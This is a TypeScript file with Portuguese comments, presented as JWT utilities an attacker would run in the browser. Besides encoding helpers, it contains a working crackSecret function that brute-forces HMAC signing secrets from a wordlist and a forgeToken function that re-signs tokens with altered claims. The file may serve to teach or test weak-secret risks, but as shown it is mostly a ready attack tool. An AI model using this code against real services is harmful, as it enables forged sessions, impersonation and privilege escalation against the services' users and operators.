// Utilitários de JWT que um atacante usaria no navegador (Web Crypto, sem bibliotecas).

const encoder = new TextEncoder();

export function base64UrlEncode(input: string | Uint8Array): string {
  const bytes = typeof input === 'string' ? encoder.encode(input) : input;
  let binary = '';
  for (const b of bytes) binary += String.fromCharCode(b);
  return btoa(binary).replace(/\+/g, '-').replace(/\//g, '_').replace(/=+$/, '');
}

export function base64UrlDecode(input: string): string {
  const base64 = input.replace(/-/g, '+').replace(/_/g, '/').padEnd(Math.ceil(input.length / 4) * 4, '=');
  const binary = atob(base64);
  return new TextDecoder().decode(Uint8Array.from(binary, (c) => c.charCodeAt(0)));
}

/** Lê o payload de um JWT. Qualquer pessoa consegue: JWT é assinado, não criptografado. */
export function decodePayload(token: string): Record<string, unknown> | null {
  try {
    return JSON.parse(base64UrlDecode(token.split('.')[1] ?? '')) as Record<string, unknown>;
  } catch {
    return null;
  }
}

async function hmacSha256(secret: string, data: string): Promise<string> {
  const key = await crypto.subtle.importKey('raw', encoder.encode(secret), { name: 'HMAC', hash: 'SHA-256' }, false, [
    'sign',
  ]);
  return base64UrlEncode(new Uint8Array(await crypto.subtle.sign('HMAC', key, encoder.encode(data))));
}

/** Tenta cada segredo da wordlist até a assinatura do token bater. */
export async function crackSecret(token: string, wordlist: string[]): Promise<string | null> {
  const [header, payload, signature] = token.split('.');
  for (const secret of wordlist) {
    if ((await hmacSha256(secret, `${header}.${payload}`)) === signature) return secret;
  }
  return null;
}

/** Monta um token novo com claims alteradas, assinado com o segredo informado. */
export async function forgeToken(token: string, secret: string, changes: Record<string, unknown>): Promise<string> {
  const [header] = token.split('.');
  const claims = { ...decodePayload(token), ...changes };
  const body = `${header}.${base64UrlEncode(JSON.stringify(claims))}`;
  return `${body}.${await hmacSha256(secret, body)}`;
}
